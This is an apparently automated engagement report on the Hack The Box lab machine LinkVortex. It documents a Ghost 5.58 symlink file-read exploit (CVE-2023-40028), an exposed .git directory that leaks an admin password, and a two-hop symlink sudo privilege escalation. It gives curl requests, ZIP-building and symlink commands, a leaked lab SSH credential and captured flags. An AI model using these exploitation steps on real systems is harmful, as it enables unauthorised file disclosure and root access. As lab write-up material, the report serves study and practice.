# LinkVortex (HTB machine 638)

- **Difficulty** 38 (Easy), Linux
- **Started** 2026-11-26T21:40:38Z, IP `10.129.231.194`
- **ArTeX task** 73
- **User flag** `35b33330cd6a77f6a6bb611f273c914a` — accepted
- **Root flag** `13d265679cd6db84c55b42681eb92f4e` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 114 blobs referencing `10.129.231.194`.
- ArTeX task `73`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Ghost 5.58 (CVE-2023-40028): authenticated admin can read arbitrary files via a symlink embedded in the DB-import ZIP, exposed through /content/images/; read … (finding #140, `arbitrary-file-read`)
  - **high** — sudo NOPASSWD /usr/bin/bash /opt/ghost/clean_symlink.sh *.png can be abused with a two-hop symlink to read /root/root.txt as root (CHECK_CONTENT=true is … (finding #141, `privilege-escalation`)
  - **high** — dev.linkvortex.htb exposes its full .git directory; the developer's modified authentication test leaks the production Ghost admin password '<password omitted>' … (finding #142, `exposed-git-repository`)

## Evidence-backed expansion

### Enumeration

- Asset: linkvortex.htb / 10.129.231.194, Ghost v5.58 (Content-Version: v5.58), Ubuntu 22.04.5 LTS. (finding #140)
- Interface: POST /ghost/api/admin/db/ (Content API admin DB import) with importfile=<zip>; exposure via GET /content/images/2024/<name>. (finding #140)
- Prerequisite: valid Ghost admin session cookie (ghost-admin-api-session). In this engagement that was obtained via the separate exposed-.git finding. (finding #140)
- Not affected via theme upload: in 5.58 the theme route validates symlinks with gscan and returns GS030-ASSET-SYM (422), so the DB-import route is the working path. (finding #140)
- Host: linkvortex (10.129.231.194), Ubuntu 22.04.5 LTS, hostname linkvortex. (finding #141)
- Account: bob (uid=1001, gid=1001, groups=1001). (finding #141)
- Asset: /opt/ghost/clean_symlink.sh (root-owned, -rwxr--r--, 745 bytes) and its sudoers entry. (finding #141)
- Sudo rule: (ALL) NOPASSWD: <redacted> /opt/ghost/clean_symlink.sh *.png with env_keep+=CHECK_CONTENT. (finding #141)
- Parameter: the single $1 link argument matched by the *.png sudoers glob. (finding #141)
- Asset: dev.linkvortex.htb (10.129.231.194, TCP/80, Apache). (finding #142)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #140 (high, `arbitrary-file-read`) — Ghost 5.58 (CVE-2023-40028): authenticated admin can read arbitrary files via a symlink embedded in the DB-import ZIP, exposed through /content/images/; read /etc/passwd and the …**
- **Attack path:** The Ghost 5.58 instance at http://linkvortex.htb (10.129.231.194) accepts a ZIP file at the authenticated admin endpoint POST /ghost/api/admin/db/ and extracts it under content/images/ without rejecting symbolic-link entries. An admin can therefore plant a symlink pointing at any file readable by the node service account and then fetch that file through the public static path /content/images/<year>/<name>. This was executed live and used to read /etc/passwd and /var/lib/ghost/config.production.json.
- **Reproduction / commands:** (1) Obtain an admin session (here via admin@linkvortex.htb / <password omitted> from the exposed .git finding): curl -s --noproxy '*' --resolve linkvortex.htb:80:10.129.231.194 -i -X POST \ http://linkvortex.htb/ghost/api/admin/session/ \ Response: HTTP/1.1 201 Created … (2) Build a ZIP whose single entry is a Unix symlink named exploit/content/images/2024/aaaa1111bbbb.png whose link target is the absolute path to read: python3 - <<'EOF' zi = zipfile.ZipInfo('exploit/content/images/2024/aaaa1111bbbb.png') zi.create_system = 3 # Unix … (3) Upload via the DB import endpoint with the admin cookie: <redacted> -s --noproxy '*' --resolve linkvortex.htb:80:10.129.231.194 -b cookies.txt \ Response body: {"db":[],"problems":[]} — the import succeeds and the symlink is materialised under content/images/2024/. (4) Read the file back through the public static path: curl -s --noproxy '*' --resolve linkvortex.htb:80:10.129.231.194 \ http://linkvortex.htb/content/images/2024/aaaa1111bbbb.png

**Finding #141 (high, `privilege-escalation`) — sudo NOPASSWD /usr/bin/bash /opt/ghost/clean_symlink.sh *.png can be abused with a two-hop symlink to read /root/root.txt as root (CHECK_CONTENT=true is preserved), yielding full …**
- **Attack path:** The sudoers rule on linkvortex lets the low-privileged user bob run /usr/bin/bash /opt/ghost/clean_symlink.sh *.png as root without a password, and the script's "is this a dangerous symlink?" check only inspects the first hop of the link text. By chaining a bob-controlled intermediate symlink (pwn.png -> /tmp/pv2/y, y -> /root/root.txt) the check passes, the quarantined link is then cated by the root-run script, and /root/root.txt is disclosed — a local privilege escalation from bob (uid 1001) to root file access.
- **Reproduction / commands:** (1) SSH to the host as bob (bob:fibber-talented-worth, leaked from Ghost config.production.json); confirm identity and the sudo rule: id; hostname (2) Create the two-hop symlink chain in a bob-writable directory: mkdir -p /tmp/pv2 && cd /tmp/pv2 (3) Trigger the root-run script with CHECK_CONTENT set (preserved by sudo via env_keep): CHECK_CONTENT=true sudo /usr/bin/bash /opt/ghost/clean_symlink.sh pwn.png (4) The script reports the link as non-critical, moves it to quarantine, and cats it as root, printing the contents of /root/root.txt: Link found [ pwn.png ] , moving it to quarantine Content: Control: replacing step 2 with ln -sf /root/root.txt pwn.png makes the script …

**Finding #142 (high, `exposed-git-repository`) — dev.linkvortex.htb exposes its full .git directory; the developer's modified authentication test leaks the production Ghost admin password '<password omitted>' …**
- **Attack path:** The virtual host dev.linkvortex.htb on 10.129.231.194 (Apache) serves the entire working copy of the Ghost source repository, including .git/ with directory autoindex enabled. The served .git/index records a local, uncommitted modification to ghost/core/test/regression/api/admin/authentication.test.js in which the test password was changed from thisissupersafe to <password omitted>. That value is the live production password for the Ghost administrator admin@linkvortex.htb, giving an unauthenticated attacker full admin access to the linkvortex.htb blog.
- **Reproduction / commands:** (1) Map the vhosts (target IP 10.129.231.194): printf '10.129.231.194 linkvortex.htb dev.linkvortex.htb\n' >> /etc/hosts (2) Confirm the exposed repository root and ref: curl -s --noproxy '*' --resolve dev.linkvortex.htb:80:10.129.231.194 \ http://dev.linkvortex.htb/.git/HEAD # <hex omitted> curl -s --noproxy '*' --resolve dev.linkvortex.htb:80:10.129.231.194 \ … (3) List the objects directory (Apache autoindex) to locate the pack: curl -s --noproxy '*' --resolve dev.linkvortex.htb:80:10.129.231.194 \ http://dev.linkvortex.htb/.git/objects/pack/ # pack-<hex omitted>.{idx,pack}, pack = 17M (4) Dump the repo. Either run git-dumper http://dev.linkvortex.htb/.git/ ./rg, or reconstruct it manually: download .git/index, .git/HEAD, .git/packed-refs, .git/objects/pack/pack-<hex omitted>.{idx,pack}, and the two loose objects referenced by the index into a synthetic …

### Privilege escalation

- **Finding #141 (high) — sudo NOPASSWD /usr/bin/bash /opt/ghost/clean_symlink.sh *.png can be abused with a two-hop symlink to read /root/root.txt as root (CHECK_CONTENT=true …:** The sudoers rule on linkvortex lets the low-privileged user bob run /usr/bin/bash /opt/ghost/clean_symlink.sh *.png as root without a password, and the script's "is this a dangerous symlink?" check only inspects the first hop of the link text. By chaining a bob-controlled intermediate symlink (pwn.png -> /tmp/pv2/y, y -> /root/root.txt) the check passes, the quarantined link is then cated by the root-run script, and /root/root.txt is disclosed — a local privilege escalation …
- **Finding #142 (high) — dev.linkvortex.htb exposes its full .git directory; the developer's modified authentication test leaks the production Ghost admin password '<password …:** The virtual host dev.linkvortex.htb on 10.129.231.194 (Apache) serves the entire working copy of the Ghost source repository, including .git/ with directory autoindex enabled. The served .git/index records a local, uncommitted modification to ghost/core/test/regression/api/admin/authentication.test.js in which the test password was changed from thisissupersafe to <password omitted>. That value is the live production password for the Ghost administrator admin@linkvortex.htb …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 638).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=73` has status `done`, completed `2026-11-26T21:49:31.888403+00:00`.
- Findings recorded for this task: 3 (finding IDs #140, #141, #142).
- Measured impact recorded in finding reports: #140: 2 of 2 targeted, permission-readable files were returned in full (100%): /etc/passwd (21 lines, including node:x:1000:1000::/home/node:/bin/bash) and /var/lib/ghost/config.production.json (full JSON including the SMTP auth block). /etc/shadow was attempted and returned the Ghost … | #141: 1 of 1 crafted two-hop symlink chains read the root-only file (the control — a direct pwn.png -> /root/root.txt link — is rejected by the script's (etc | root) filter, so the chain is required, not incidental). Depth reached: /root/root.txt (root home, mode root-only) — i.e. the …

### Source references

- Queue entry: `notes/queue.json` (id 638, slug `linkvortex-638`, state `solved`, retired `true`).
- Task record: `data/tasks/73/` (18 files; task name `HTB LinkVortex (10.129.231.194)`).
- Local ARTEX task DB findings: #140, #141, #142.
- Captured transcripts: `data/transcripts/conv-141.jsonl`, `data/transcripts/conv-142.jsonl`, `data/transcripts/conv-143.jsonl`, `data/transcripts/exp73-planner.jsonl`, `data/transcripts/exp73-worker-i935.jsonl`, `data/transcripts/exp73-worker-i944.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 114 blobs referencing `10.129.231.194`.
- Historical ARTEX run log: `.work/logs/box-638.log` (main checkout).
